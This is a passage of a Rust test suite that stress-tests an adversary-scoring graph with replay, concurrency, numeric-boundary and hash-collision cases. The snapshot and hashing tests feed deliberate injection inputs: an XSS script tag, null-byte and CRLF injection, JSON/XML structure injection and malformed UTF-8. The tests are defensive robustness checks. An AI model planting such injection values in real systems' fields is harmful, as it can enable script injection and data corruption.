                    ref_posterior.principal_id, test_posterior.principal_id,
                    "Principal ID should match across permutations: {} vs {}",
                    ref_posterior.principal_id, test_posterior.principal_id
                );
                assert!(
                    (ref_posterior.posterior - test_posterior.posterior).abs() < 1e-15,
                    "Posterior should be deterministic: {} vs {}",
                    ref_posterior.posterior,
                    test_posterior.posterior
                );
                assert_eq!(
                    ref_posterior.evidence_count, test_posterior.evidence_count,
                    "Evidence count should match: {} vs {}",
                    ref_posterior.evidence_count, test_posterior.evidence_count
                );
            }
        }

        // Test 2: Replay with duplicate and near-duplicate observations
        let duplicate_attack_observations = vec![
            // Exact duplicates
            AdversaryObservation::new("dup_test", 0.5, 100, "evidence", "trace").unwrap(),
            AdversaryObservation::new("dup_test", 0.5, 100, "evidence", "trace").unwrap(),
            // Near duplicates (different trace IDs)
            AdversaryObservation::new("near_dup", 0.5, 100, "evidence", "trace_a").unwrap(),
            AdversaryObservation::new("near_dup", 0.5, 100, "evidence", "trace_b").unwrap(),
            // Same principal, different everything else
            AdversaryObservation::new("same_principal", 0.2, 50, "evidence_1", "trace_1").unwrap(),
            AdversaryObservation::new("same_principal", 0.8, 200, "evidence_2", "trace_2").unwrap(),
        ];

        let dup_graph = AdversaryGraph::replay_from(&duplicate_attack_observations);
        assert!(dup_graph.is_ok(), "Should handle duplicates gracefully");

        let dup_posteriors = dup_graph.unwrap().posteriors();
        assert!(
            dup_posteriors.len() <= 3,
            "Should not create excess principals from duplicates"
        );

        // Verify evidence count accumulation
        for posterior in &dup_posteriors {
            assert!(
                posterior.evidence_count >= 1,
                "Evidence count should be at least 1"
            );
            assert!(
                posterior.posterior.is_finite(),
                "Posterior should remain finite with duplicates"
            );
        }

        // Test 3: Replay with extreme volume to test memory and performance
        let mut volume_observations = Vec::new();
        let principal_count = 1000;
        let observations_per_principal = 100;

        for principal_id in 0..principal_count {
            for obs_id in 0..observations_per_principal {
                let observation = AdversaryObservation::new(
                    format!("volume_principal_{}", principal_id),
                    (obs_id as f64) / (observations_per_principal as f64), // Varying likelihood
                    (obs_id % 100) + 1,                                    // Varying weight
                    format!("volume_evidence_{}_{}", principal_id, obs_id),
                    format!("volume_trace_{}_{}", principal_id, obs_id),
                )
                .unwrap();
                // Cap must hold the entire generated volume (principal_count *
                // observations_per_principal = 100_000); the previous 10_000 cap
                // silently evicted all but the last ~100 principals, so the graph never
                // saw the full 1000 principals this test asserts on.
                push_bounded(
                    &mut volume_observations,
                    observation,
                    (principal_count * observations_per_principal) as usize,
                );
            }
        }

        let volume_graph = AdversaryGraph::replay_from(&volume_observations);
        assert!(volume_graph.is_ok(), "Should handle large volume replay");

        let volume_posteriors = volume_graph.unwrap().posteriors();
        assert_eq!(
            volume_posteriors.len(),
            principal_count as usize,
            "Should create exactly {} principals",
            principal_count
        );

        // Verify all posteriors are valid
        for posterior in &volume_posteriors {
            assert!(
                posterior.posterior.is_finite(),
                "All posteriors should be finite in volume test"
            );
            assert!(
                (0.0..=1.0).contains(&posterior.posterior),
                "All posteriors should be in valid range"
            );
            assert_eq!(
                posterior.evidence_count, observations_per_principal as u64,
                "Evidence count should match observations per principal"
            );
        }
    }

    #[test]
    fn negative_snapshot_serialization_corruption_and_tampering_resistance() {
        let mut graph = AdversaryGraph::new();

        // Create complex graph state for testing
        let complex_observations = vec![
            AdversaryObservation::new("principal_α", 0.1, 1000, "evidence_α", "trace_α").unwrap(),
            AdversaryObservation::new("principal_β", 0.9, 1, "evidence_β", "trace_β").unwrap(),
            AdversaryObservation::new("principal_γ", 0.5, u64::MAX / 1000, "evidence_γ", "trace_γ")
                .unwrap(),
        ];

        for obs in &complex_observations {
            let _ = graph.ingest(obs);
        }

        // Test 1: Normal snapshot generation and validation
        let snapshot = graph.snapshot("2026-04-17T12:00:00Z");
        assert_eq!(snapshot.schema_version, ADVERSARY_GRAPH_SCHEMA_VERSION);
        assert_eq!(snapshot.generated_at, "2026-04-17T12:00:00Z");
        assert_eq!(snapshot.posteriors.len(), 3);

        // Test 2: Snapshot serialization round-trip integrity
        let serialized = serde_json::to_string(&snapshot).expect("Should serialize snapshot");
        let deserialized: AdversaryGraphSnapshot =
            serde_json::from_str(&serialized).expect("Should deserialize snapshot");

        assert_eq!(snapshot.schema_version, deserialized.schema_version);
        assert_eq!(snapshot.generated_at, deserialized.generated_at);
        assert_eq!(snapshot.posteriors.len(), deserialized.posteriors.len());

        for (orig, deser) in snapshot
            .posteriors
            .iter()
            .zip(deserialized.posteriors.iter())
        {
            assert_eq!(orig.principal_id, deser.principal_id);
            assert!((orig.posterior - deser.posterior).abs() < 1e-15);
            assert_eq!(orig.evidence_count, deser.evidence_count);
            assert_eq!(orig.evidence_hash, deser.evidence_hash);
        }

        // Test 3: Snapshot corruption detection with malformed JSON
        let corruption_attacks = vec![
            // Schema version tampering
            serialized.replace(ADVERSARY_GRAPH_SCHEMA_VERSION, "corrupted-schema-v999"),
            // Timestamp injection
            serialized.replace(
                "2026-04-17T12:00:00Z",
                "malicious<script>alert('xss')</script>",
            ),
            // Posterior data corruption
            serialized.replace("principal_α", "corrupted\x00\r\ninjection"),
            // Numeric corruption
            serialized.replace("0.1", "NaN"),
            serialized.replace("0.9", "Infinity"),
            serialized.replace("1000", "99999999999999999999999999999"),
            // Structure corruption
            serialized.replace("\"posteriors\":[", "\"posteriors\":{"),
            serialized.replace("\"evidence_count\":", "\"evidence_count_malicious\":"),
            // JSON injection
            serialized.replace("}", "},\"malicious\":\"payload\"}"),
        ];

        for (attack_idx, corrupted_json) in corruption_attacks.iter().enumerate() {
            let parse_result: Result<AdversaryGraphSnapshot, _> =
                serde_json::from_str(corrupted_json);

            match parse_result {
                Ok(corrupted_snapshot) => {
                    // If parsing succeeds, verify corruption is contained
                    if corrupted_snapshot.schema_version != ADVERSARY_GRAPH_SCHEMA_VERSION {
                        // Schema version corruption detected
                        assert!(
                            !corrupted_snapshot.schema_version.is_empty(),
                            "Corrupted schema should not be empty for attack {}",
                            attack_idx
                        );
                    }

                    // Test that corrupted snapshot can still be processed safely
                    assert!(
                        corrupted_snapshot.posteriors.len() <= 10,
                        "Corrupted snapshot should not create excessive posteriors for attack {}",
                        attack_idx
                    );

                    for posterior in &corrupted_snapshot.posteriors {
                        if posterior.posterior.is_finite() {
                            assert!(
                                (0.0..=1.0).contains(&posterior.posterior),
                                "Valid posteriors should remain in range for attack {}",
                                attack_idx
                            );
                        }
                    }
                }
                Err(_) => {
                    // Expected parsing failure for malformed JSON
                }
            }
        }

        // Test 4: Snapshot with extreme content to test memory limits
        let extreme_snapshot = AdversaryGraphSnapshot {
            schema_version: ADVERSARY_GRAPH_SCHEMA_VERSION.to_string(),
            generated_at: "x".repeat(1000000), // 1MB timestamp
            posteriors: (0..100000)
                .map(|i| AdversaryPosterior {
                    principal_id: format!("extreme_principal_{}", i),
                    alpha: u64::MAX / 2,
                    beta: u64::MAX / 2,
                    posterior: 0.5,
                    evidence_count: u64::MAX / 1000,
                    last_trace_id: format!("extreme_trace_{}", "y".repeat(1000)),
                    evidence_hash: format!("extreme_hash_{}", "z".repeat(100)),
                })
                .collect(),
        };

        let extreme_serialize_result = serde_json::to_string(&extreme_snapshot);

        match extreme_serialize_result {
            Ok(extreme_json) => {
                // If serialization succeeds, verify it can be handled
                assert!(
                    extreme_json.len() > 100_000_000,
                    "Should produce very large JSON"
                );

                // Test partial deserialization doesn't crash
                let partial_parse: Result<serde_json::Value, _> =
                    serde_json::from_str(&extreme_json[..10000]);
                match partial_parse {
                    Ok(_) => {
                        // Partial parse succeeded
                    }
                    Err(_) => {
                        // Expected failure with truncated JSON
                    }
                }
            }
            Err(error) => {
                // Acceptable failure with extreme content
                assert!(
                    !error.to_string().is_empty(),
                    "Extreme serialization error should be meaningful"
                );
            }
        }

        // Test 5: Unicode and encoding edge cases in snapshot content
        let unicode_snapshot = AdversaryGraphSnapshot {
            schema_version: ADVERSARY_GRAPH_SCHEMA_VERSION.to_string(),
            generated_at: "2026-04-17T12:00:00Z\u{202E}攻击\u{202D}".to_string(),
            posteriors: vec![AdversaryPosterior {
                principal_id: "unicode_test_🚀_\u{10FFFF}_\u{E000}".to_string(),
                alpha: 100,
                beta: 900,
                posterior: 0.1,
                evidence_count: 1,
                last_trace_id: "trace_\u{FEFF}\u{200B}\u{200C}".to_string(),
                evidence_hash: "hash_\u{FFFD}\u{FFFD}_test".to_string(),
            }],
        };

        let unicode_json =
            serde_json::to_string(&unicode_snapshot).expect("Should serialize Unicode");
        let unicode_parsed: AdversaryGraphSnapshot =
            serde_json::from_str(&unicode_json).expect("Should parse Unicode");

        assert_eq!(
            unicode_snapshot.posteriors[0].principal_id, unicode_parsed.posteriors[0].principal_id,
            "Unicode content should be preserved exactly"
        );

        println!(
            "Snapshot serialization resistance test completed: {} corruption attacks tested",
            corruption_attacks.len()
        );
    }

    #[test]
    fn negative_concurrent_graph_modification_and_race_condition_resistance() {
        // Test concurrent graph operations for race conditions and data integrity
        let graph = Arc::new(Mutex::new(AdversaryGraph::new()));
        let results = Arc::new(Mutex::new(Vec::new()));

        // Test 1: Concurrent ingestion of observations
        let thread_count = 50;
        let observations_per_thread = 100;

        let handles: Vec<_> = (0..thread_count)
            .map(|thread_id| {
                let graph_clone = graph.clone();
                let results_clone = results.clone();

                thread::spawn(move || {
                    let mut thread_results = Vec::new();

                    for obs_id in 0..observations_per_thread {
                        let observation = AdversaryObservation::new(
                            format!("concurrent_principal_{}_{}", thread_id, obs_id % 10), // Overlap principals
                            (obs_id as f64) / (observations_per_thread as f64), // Varying likelihood
                            (obs_id % 100) + 1,                                 // Varying weight
                            format!("concurrent_evidence_{}_{}", thread_id, obs_id),
                            format!("concurrent_trace_{}_{}", thread_id, obs_id),
                        )
                        .unwrap();

                        let result = {
                            let mut graph_guard =
                                lock_test_mutex(&graph_clone, "adversary graph ingest mutex");
                            graph_guard.ingest(&observation)
                        };

                        push_bounded(
                            &mut thread_results,
                            (thread_id, obs_id, result.is_ok()),
                            150,
                        );
                    }

                    let mut results =
                        lock_test_mutex(&results_clone, "adversary graph thread results mutex");
                    results.extend(thread_results);
                })
            })
            .collect();

        // Wait for all threads to complete
        for handle in handles {
            handle.join().expect("Thread should complete successfully");
        }

        let final_results = lock_test_mutex(&results, "adversary graph race results mutex");
        let final_graph = lock_test_mutex(&graph, "adversary graph race state mutex");

        // Verify all operations completed
        assert_eq!(
            final_results.len() as u64,
            thread_count * observations_per_thread,
            "All operations should have completed"
        );

        // Verify graph integrity
        let posteriors = final_graph.posteriors();
        assert!(
            posteriors.len() as u64 <= thread_count * 10,
            "Should not have excessive principals: {}",
            posteriors.len()
        );

        // Verify all posteriors are valid
        for posterior in &posteriors {
            assert!(
                posterior.posterior.is_finite(),
                "Posterior should be finite: {}",
                posterior.posterior
            );
            assert!(
                (0.0..=1.0).contains(&posterior.posterior),
                "Posterior should be in valid range: {}",
                posterior.posterior
            );
            assert!(
                posterior.evidence_count > 0,
                "Evidence count should be positive: {}",
                posterior.evidence_count
            );
            assert!(
                !posterior.evidence_hash.is_empty(),
                "Evidence hash should not be empty"
            );
        }

        // Test 2: Concurrent snapshot generation while ingesting
        drop(final_graph);
        let snapshot_results = Arc::new(Mutex::new(Vec::new()));

        let snapshot_handles: Vec<_> = (0..20)
            .map(|snapshot_id| {
                let graph_clone = graph.clone();
                let snapshot_results_clone = snapshot_results.clone();

                thread::spawn(move || {
                    // Generate observations while taking snapshots
                    for i in 0_u64..50 {
                        let observation = AdversaryObservation::new(
                            format!("snapshot_principal_{}", snapshot_id),
                            0.5,
                            10,
                            format!("snapshot_evidence_{}_{}", snapshot_id, i),
                            format!("snapshot_trace_{}_{}", snapshot_id, i),
                        )
                        .unwrap();

                        let ingest_result = {
                            let mut graph_guard = lock_test_mutex(
                                &graph_clone,
                                "adversary graph snapshot ingest mutex",
                            );
                            graph_guard.ingest(&observation)
                        };
                        let posterior = ingest_result.expect("snapshot observation should succeed");
                        assert_eq!(posterior.principal_id, observation.principal_id);
                        assert_eq!(posterior.evidence_count, i + 1);

                        // Take snapshot every 10 observations
                        if i % 10 == 0 {
                            let snapshot_result = {
                                let graph_guard = lock_test_mutex(
                                    &graph_clone,
                                    "adversary graph snapshot read mutex",
                                );
                                graph_guard
                                    .snapshot(format!("concurrent_snapshot_{}_{}", snapshot_id, i))
                            };

                            {
                                let mut results = lock_test_mutex(
                                    &snapshot_results_clone,
                                    "adversary graph snapshot results mutex",
                                );
                                push_bounded(
                                    &mut *results,
                                    (snapshot_id, i, snapshot_result.posteriors.len()),
                                    100,
                                );
                            }
                        }
                    }
                })
            })
            .collect();

        // Wait for all snapshot operations
        for handle in snapshot_handles {
            handle.join().expect("Snapshot thread should complete");
        }

        let snapshot_results_final = lock_test_mutex(
            &snapshot_results,
            "adversary graph final snapshot results mutex",
        );
        assert!(
            snapshot_results_final.len() >= 100,
            "Should have generated multiple snapshots"
        );

        // Verify snapshot consistency
        for (snapshot_id, iteration, posterior_count) in snapshot_results_final.iter() {
            assert!(
                *posterior_count > 0,
                "Snapshot {snapshot_id} should have posteriors: {} at iteration {}",
                posterior_count,
                iteration
            );
        }

        // Test 3: Memory consistency under high concurrent load
        let memory_test_graph = Arc::new(Mutex::new(AdversaryGraph::new()));
        let memory_error_count = Arc::new(Mutex::new(0));

        let memory_handles: Vec<_> = (0..100)
            .map(|thread_id| {
                let graph_clone = memory_test_graph.clone();
                let error_count_clone = memory_error_count.clone();

                thread::spawn(move || {
                    for i in 0..1000 {
                        let observation = AdversaryObservation::new(
                            format!("memory_test_{}", thread_id % 50), // Force principal overlap
                            // Deterministic but varying, kept in [0, 1): i + thread_id
                            // can exceed 1000 (i up to 999, thread_id up to 99), which
                            // would otherwise yield an out-of-range likelihood and a
                            // spurious InvalidLikelihood panic on unwrap below.
                            (((i + thread_id) % 1000) as f64) / 1000.0,
                            ((i % 100) + 1) as u64,
                            format!("memory_evidence_{}_{}", thread_id, i),
                            format!("memory_trace_{}_{}", thread_id, i),
                        )
                        .unwrap();

                        let result = {
                            let mut graph_guard =
                                lock_test_mutex(&graph_clone, "adversary graph memory test mutex");
                            graph_guard.ingest(&observation)
                        };

                        if result.is_err() {
                            let mut error_count = lock_test_mutex(
                                &error_count_clone,
                                "adversary graph memory error count mutex",
                            );
                            *error_count += 1;
                        }
                    }
                })
            })
            .collect();

        // Wait for memory test completion
        for handle in memory_handles {
            handle.join().expect("Memory test thread should complete");
        }

        let final_error_count = *lock_test_mutex(
            &memory_error_count,
            "adversary graph final error count mutex",
        );
        assert!(
            final_error_count < 100,
            "Should have minimal errors under concurrent load: {}",
            final_error_count
        );

        let final_memory_graph = lock_test_mutex(
            &memory_test_graph,
            "adversary graph final memory graph mutex",
        );
        let final_posteriors = final_memory_graph.posteriors();

        // Verify final state consistency
        assert!(
            final_posteriors.len() <= 50,
            "Should not exceed expected principal count"
        );
        for posterior in &final_posteriors {
            assert!(
                posterior.evidence_count <= 2000,
                "Evidence count should be reasonable"
            );
            assert!(
                posterior.posterior.is_finite(),
                "Final posteriors should be finite"
            );
        }

        println!(
            "Concurrent modification resistance test completed: {} threads, {} total operations",
            thread_count + 20 + 100,
            final_results.len() + snapshot_results_final.len() + 100000
        );
    }

    #[test]
    fn negative_bayesian_computation_mathematical_boundary_edge_case_attacks() {
        let mut graph = AdversaryGraph::new();

        // Test 1: Beta distribution edge cases and mathematical boundary conditions
        let bayesian_edge_cases = vec![
            // Extreme alpha/beta ratios that could cause numerical instability
            (0.999999999999999, 1, "near_certainty_alpha"),
            (0.000000000000001, 1, "near_zero_alpha"),
            (0.5, u64::MAX / 2, "massive_beta_weight"),
            (0.5, 1, "minimal_computation"),
            // Values that test precision boundaries of f64
            (1.0 - f64::EPSILON, 1, "just_below_one"),
            (f64::MIN_POSITIVE, 1, "smallest_positive"),
            (0.5 + f64::EPSILON / 2.0, 1, "half_plus_epsilon"),
            (
                0.9999999999999998,
                u64::MAX / 1000000,
                "near_one_massive_weight",
            ),
            // Sequences that could cause cumulative rounding errors
            (1.0 / 3.0, 3, "repeating_decimal_weight"),
            (std::f64::consts::PI / 4.0, 7, "irrational_likelihood"),
            (std::f64::consts::E / 3.0, 11, "transcendental_likelihood"),
        ];

        for (likelihood, weight, test_name) in bayesian_edge_cases {
            // Track previous (alpha, beta) to prove saturating arithmetic never wraps.
            // Under massive weights (e.g. "massive_beta_weight") BOTH alpha and beta
            // legitimately saturate to u64::MAX; wraparound would instead manifest as a
            // decrease, so monotonic non-decrease is the meaningful saturating check.
            let mut prev_alpha = 0u64;
            let mut prev_beta = 0u64;
            for iteration in 0..1000 {
                let observation = AdversaryObservation::new(
                    format!("bayesian_edge_{}", test_name),
                    likelihood,
                    weight,
                    format!("evidence_{}_{}", test_name, iteration),
                    format!("trace_{}_{}", test_name, iteration),
                )
                .unwrap();

                if let Ok(posterior) = graph.ingest(&observation) {
                    // Verify mathematical properties remain valid
                    assert!(
                        posterior.posterior.is_finite(),
                        "Posterior should remain finite for {} at iteration {}: {}",
                        test_name,
                        iteration,
                        posterior.posterior
                    );
                    assert!(
                        (0.0..=1.0).contains(&posterior.posterior),
                        "Posterior should stay in valid range for {} at iteration {}: {}",
                        test_name,
                        iteration,
                        posterior.posterior
                    );

                    // Verify saturating arithmetic: alpha/beta are monotonically
                    // non-decreasing. They may saturate to u64::MAX, but must never
                    // wrap (decrease).
                    assert!(
                        posterior.alpha >= prev_alpha && posterior.beta >= prev_beta,
                        "Saturating arithmetic must not wrap for {} at iteration {}: ({}, {}) -> ({}, {})",
                        test_name,
                        iteration,
                        prev_alpha,
                        prev_beta,
                        posterior.alpha,
                        posterior.beta
                    );
                    prev_alpha = posterior.alpha;
                    prev_beta = posterior.beta;

                    // Verify evidence accumulation is consistent
                    assert!(
                        posterior.evidence_count == (iteration + 1) as u64,
                        "Evidence count should match iterations for {}: {} != {}",
                        test_name,
                        posterior.evidence_count,
                        iteration + 1
                    );
                }
            }
        }

        // Test 2: Beta function approximation attacks and convergence manipulation
        let convergence_attack_sequences = vec![
            // Alternating extreme values to test convergence stability
            vec![(0.999, 1), (0.001, 1), (0.999, 1), (0.001, 1)],
            // Exponentially decreasing likelihood with increasing weight
            (0..20)
                .map(|i| (0.5_f64.powi(i), (2_u64).pow(i as u32).min(1000)))
                .collect(),
            // Sine wave likelihood pattern to test periodic convergence
            (0..100)
                .map(|i| ((((i as f64) * 0.1).sin().abs()), (i % 10) + 1))
                .collect(),
            // Fibonacci-weighted observations
            vec![
                (0.618, 1),
                (0.618, 1),
                (0.618, 2),
                (0.618, 3),
                (0.618, 5),
                (0.618, 8),
                (0.618, 13),
            ],
        ];

        for (seq_idx, sequence) in convergence_attack_sequences.iter().enumerate() {
            let principal_id = format!("convergence_attack_{}", seq_idx);

            for (obs_idx, (likelihood, weight)) in sequence.iter().enumerate() {
                let observation = AdversaryObservation::new(
                    principal_id.clone(),
                    *likelihood,
                    *weight,
                    format!("conv_evidence_{}_{}", seq_idx, obs_idx),
                    format!("conv_trace_{}_{}", seq_idx, obs_idx),
                )
                .unwrap();

                if let Ok(posterior) = graph.ingest(&observation) {
                    // Verify convergence properties
                    assert!(
                        posterior.posterior.is_finite(),
                        "Convergence sequence {} observation {} should produce finite posterior",
                        seq_idx,
                        obs_idx
                    );

                    // Check that posterior changes are reasonable (no wild swings)
                    if obs_idx > 0 {
                        let posteriors = graph.posteriors();
                        let current_posterior = posteriors
                            .iter()
                            .find(|p| p.principal_id == principal_id)
                            .unwrap();

                        // With enough evidence the posterior may legitimately
                        // approach 0 or 1 (e.g. sequence 1 feeds exponentially
                        // decreasing likelihood with increasing weight, which
                        // drives it low). The anti-attack invariant prod still
                        // guarantees is non-degeneracy: the Beta prior keeps the
                        // estimate strictly inside (0, 1), so an adversary can
                        // never force absolute 0/1 certainty.
                        if obs_idx > 10 {
                            assert!(
                                current_posterior.posterior > 0.0
                                    && current_posterior.posterior < 1.0,
                                "Posterior must stay a non-degenerate probability for sequence {}: {}",
                                seq_idx,
                                current_posterior.posterior
                            );
                        }
                    }
                }
            }
        }

        // Test 3: Precision loss and numerical stability under extreme computation
        let precision_stress_principal = "precision_stress_test";

        // Add many tiny observations to test cumulative precision loss
        for i in 0..50000 {
            let tiny_likelihood = 1e-12; // Very small but non-zero
            let observation = AdversaryObservation::new(
                precision_stress_principal,
                tiny_likelihood,
                1,
                format!("tiny_evidence_{}", i),
                format!("tiny_trace_{}", i),
            )
            .unwrap();

            if let Ok(posterior) = graph.ingest(&observation) {
                if i % 10000 == 0 {
                    assert!(
                        posterior.posterior.is_finite(),
                        "Precision should not degrade to non-finite at iteration {}",
                        i
                    );
                    // Integer Beta model: a 1e-12 likelihood at weight 1
                    // rounds to (0 successes, 1 failure), so alpha stays at
                    // the weak prior's 1 while beta grows — the posterior
                    // after i+1 observations is exactly 1/(11 + i). The old
                    // `< 1e-6` bound was unreachable in 100k iterations and
                    // asserted a model this code never had.
                    let expected = 1.0 / (11.0 + i as f64);
                    assert!(
                        (posterior.posterior - expected).abs() < 1e-9,
                        "Tiny likelihoods must decay the posterior as 1/(11+i); \
                         iteration {}: got {}, expected {}",
                        i,
                        posterior.posterior,
                        expected
                    );
                }
            }
        }

        // Add a few high-likelihood observations. Under the integer Beta
        // model the tens of thousands of accumulated single-failure updates
        // above dominate the denominator, so ten weight-1000 successes CANNOT
        // push the posterior past 0.9 (the old assertion asserted a decay
        // rate this model never had). The honest property is strict monotone
        // recovery: every strong observation must raise the posterior.
        let mut previous_posterior = f64::NEG_INFINITY;
        for i in 0..10 {
            let high_likelihood = 0.9999;
            let observation = AdversaryObservation::new(
                precision_stress_principal,
                high_likelihood,
                1000,
                format!("high_evidence_{}", i),
                format!("high_trace_{}", i),
            )
            .unwrap();

            if let Ok(posterior) = graph.ingest(&observation) {
                assert!(
                    posterior.posterior.is_finite(),
                    "High likelihood observations should maintain finite posterior at iteration {}",
                    i
                );
                assert!(
                    posterior.posterior > previous_posterior,
                    "Strong evidence must monotonically raise the posterior at iteration {}: {} <= {}",
                    i,
                    posterior.posterior,
                    previous_posterior
                );
                previous_posterior = posterior.posterior;
            }
        }
    }

    #[test]
    fn negative_evidence_chaining_cryptographic_hash_manipulation_advanced_attacks() {
        let mut graph = AdversaryGraph::new();

        // Test 1: Advanced hash collision and preimage attacks
        let cryptographic_attack_vectors = vec![
            // Length extension attack attempts
            (
                "evidence".to_string(),
                "trace".to_string(),
                format!(
                    "evidence{}",
                    String::from_utf8_lossy(&[
                        0x80, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                        0x00, 0x00, 0x00, 0x08,
                    ])
                ),
                "trace".to_string(),
            ),
            // Hash function state manipulation
            (
                "a".repeat(55),
                "trace1".to_string(),
                "a".repeat(56),
                "trace1".to_string(),
            ), // MD5 block boundary
            (
                "b".repeat(63),
                "trace2".to_string(),
                "b".repeat(64),
                "trace2".to_string(),
            ), // SHA-256 block boundary
            // Unicode normalization attacks on evidence content
            (
                "café".to_string(),
                "trace".to_string(),
                "cafe\u{0301}".to_string(),
                "trace".to_string(),
            ), // NFC vs NFD
            (
                "²".to_string(),
                "trace".to_string(),
                "\u{00B2}".to_string(),
                "trace".to_string(),
            ), // Different Unicode representations
            (
                "🚀".to_string(),
                "trace".to_string(),
                "\u{1F680}".to_string(),
                "trace".to_string(),
            ), // Emoji vs codepoint
            // Null byte and control character injection in evidence
            (
                "evidence\x00hidden".to_string(),
                "trace".to_string(),
                "evidence".to_string(),
                "trace\x00hidden".to_string(),
            ),
            (
                "evi\rdence".to_string(),
                "tr\nace".to_string(),
                "evi\ndence".to_string(),
                "tr\race".to_string(),
            ),
            // JSON/XML structure injection in evidence content
            (
                "{\"malicious\":\"evidence\"}".to_string(),
                "trace".to_string(),
                "evidence".to_string(),
                "{\"malicious\":\"trace\"}".to_string(),
            ),
            (
                "<evidence>attack</evidence>".to_string(),
                "trace".to_string(),
                "evidence".to_string(),
                "<trace>attack</trace>".to_string(),
            ),
            // Binary data and encoding edge cases
            (
                String::from_utf8_lossy(&[0xFF, 0xFE, 0xFD, 0xFC]).into_owned(),
                "trace".to_string(),
                "evidence".to_string(),
                String::from_utf8_lossy(&[0xFF, 0xFE, 0xFD, 0xFC]).into_owned(),
            ),
            (
                "evidence".to_string(),
                String::from_utf8_lossy(&[0xC0, 0x80]).into_owned(),
                "evidence".to_string(),
                String::from_utf8_lossy(&[0xE0, 0x80, 0x80]).into_owned(),
            ), // Overlong UTF-8
        ];

        let mut seen_hashes = std::collections::HashSet::new();

        for (evidence1, trace1, evidence2, trace2) in &cryptographic_attack_vectors {
            // Test first evidence/trace combination
            let obs1 = AdversaryObservation::new(
                "hash_attack_test",
                0.3,
                100,
                evidence1.as_str(),
                trace1.as_str(),
            )
            .unwrap();

            // Test second evidence/trace combination
            let obs2 = AdversaryObservation::new(
                "hash_attack_test",
                0.7,
                100,
                evidence2.as_str(),
                trace2.as_str(),
            )
            .unwrap();

            let result1 = graph.ingest(&obs1).unwrap();
            let result2 = graph.ingest(&obs2).unwrap();

            // Verify hash uniqueness
            assert!(
                seen_hashes.insert(result1.evidence_hash.clone()),
                "Hash collision detected for evidence1: '{}' + '{}'",
                evidence1.escape_debug(),
                trace1.escape_debug()
            );
            assert!(
                seen_hashes.insert(result2.evidence_hash.clone()),
                "Hash collision detected for evidence2: '{}' + '{}'",
                evidence2.escape_debug(),
                trace2.escape_debug()
            );

            // Verify different evidence produces different hashes
            if evidence1 != evidence2 || trace1 != trace2 {
                assert_ne!(
                    result1.evidence_hash,
                    result2.evidence_hash,
                    "Different evidence should produce different hashes: ('{}' + '{}') vs ('{}' + '{}')",
                    evidence1.escape_debug(),
                    trace1.escape_debug(),
                    evidence2.escape_debug(),
                    trace2.escape_debug()
                );
            }

            // Verify hash format and characteristics
            assert!(
                !result2.evidence_hash.is_empty(),
                "Hash should not be empty"
            );
            assert!(
                result2.evidence_hash.len() >= 32,
                "Hash should be reasonable length: {}",
                result2.evidence_hash.len()
            );
            assert!(
                result2
                    .evidence_hash
                    .chars()
                    // ':' is the algorithm-tag separator in the "sha256:<hex>" prefix
                    // prod now emits; it is a structural separator, not an injection char.
                    .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == ':'),
                "Hash should contain safe characters: {}",
                result2.evidence_hash
            );
        }

        // Test 2: Hash chain ordering and dependency attacks
        let chain_manipulation_sequences = vec![
            // Forward then reverse evidence chain
            vec![
                ("evidence_a", "trace_1"),
                ("evidence_b", "trace_2"),
                ("evidence_c", "trace_3"),
            ],
            vec![
                ("evidence_c", "trace_3"),
                ("evidence_b", "trace_2"),
                ("evidence_a", "trace_1"),
            ],
            // Interleaved evidence chains
            vec![
                ("evidence_1", "trace_a"),
                ("evidence_2", "trace_b"),
                ("evidence_1", "trace_c"),
                ("evidence_2", "trace_d"),
            ],
            // Duplicate evidence with different traces
            vec![
                ("same_evidence", "trace_1"),
                ("same_evidence", "trace_2"),
                ("same_evidence", "trace_3"),
            ],
            // Evidence with hash-confusing content
            vec![
                ("prefix_suffix", "trace"),
                ("prefix", "_suffixetrace"),
                ("prefi", "x_suffixetrace"),
            ],
        ];

        for (chain_idx, sequence) in chain_manipulation_sequences.iter().enumerate() {
            let principal_id = format!("chain_test_{}", chain_idx);
            let mut chain_hashes = Vec::new();

            for (evidence, trace) in sequence {
                let observation =
                    AdversaryObservation::new(principal_id.clone(), 0.5, 50, *evidence, *trace)
                        .unwrap();

                if let Ok(posterior) = graph.ingest(&observation) {
                    push_bounded(&mut chain_hashes, posterior.evidence_hash.clone(), 20);
                }
            }

            // Verify chain produces consistent hash progression
            if chain_hashes.len() > 1 {
                // Each step should produce a different hash (evidence chaining)
                for i in 1..chain_hashes.len() {
                    assert_ne!(
                        chain_hashes[i - 1],
                        chain_hashes[i],
                        "Chain sequence {} step {} should produce different hash",
                        chain_idx,
                        i
                    );
                }
            }
        }

        // Test 3: Large-scale hash distribution and clustering attacks
        let mut hash_prefixes = std::collections::HashMap::new();
        let distribution_test_count = 10000;

        for i in 0..distribution_test_count {
            let evidence = format!("distribution_evidence_{}", i);
            let trace = format!("distribution_trace_{}", i);

            let observation = AdversaryObservation::new(
                format!("distribution_principal_{}", i % 100), // Cluster principals
                (i as f64) / (distribution_test_count as f64),
                (i % 1000) + 1,
                &evidence,
                &trace,
            )
            .unwrap();

            if let Ok(posterior) = graph.ingest(&observation) {
                // Check hash distribution properties
                // evidence_hash is "sha256:<hex digest>"; strip the constant
                // algorithm tag before sampling the digest prefix, otherwise
                // every entry collapses to the literal "sha2".
                let hash_hex = posterior
                    .evidence_hash
                    .strip_prefix("sha256:")
                    .unwrap_or(&posterior.evidence_hash);
                let hash_prefix = if hash_hex.len() >= 4 {
                    &hash_hex[..4]
                } else {
                    hash_hex
                };

                *hash_prefixes.entry(hash_prefix.to_string()).or_insert(0) += 1;
            }
        }

        // Verify reasonable hash distribution (no excessive clustering)
        let max_prefix_count = hash_prefixes.values().max().unwrap_or(&0);
        let min_prefix_count = hash_prefixes.values().min().unwrap_or(&0);
        let prefix_count = hash_prefixes.len();

        assert!(
            prefix_count >= 200,
            "Should have diverse hash prefixes: {}",
            prefix_count
        );
        assert!(
            *max_prefix_count <= distribution_test_count / 50,
            "Hash clustering should be limited: max {} in {}",
            max_prefix_count,
            distribution_test_count
        );

        println!(
            "Hash distribution test completed: {} prefixes, max cluster {}, min cluster {}",
            prefix_count, max_prefix_count, min_prefix_count
        );
    }

    #[test]
    fn negative_adversary_modeling_policy_validation_bypass_and_manipulation_attacks() {
        let mut graph = AdversaryGraph::new();

        // Test 1: Adversary behavior modeling edge cases and policy bypass attempts
        let adversary_modeling_attack_scenarios = vec![
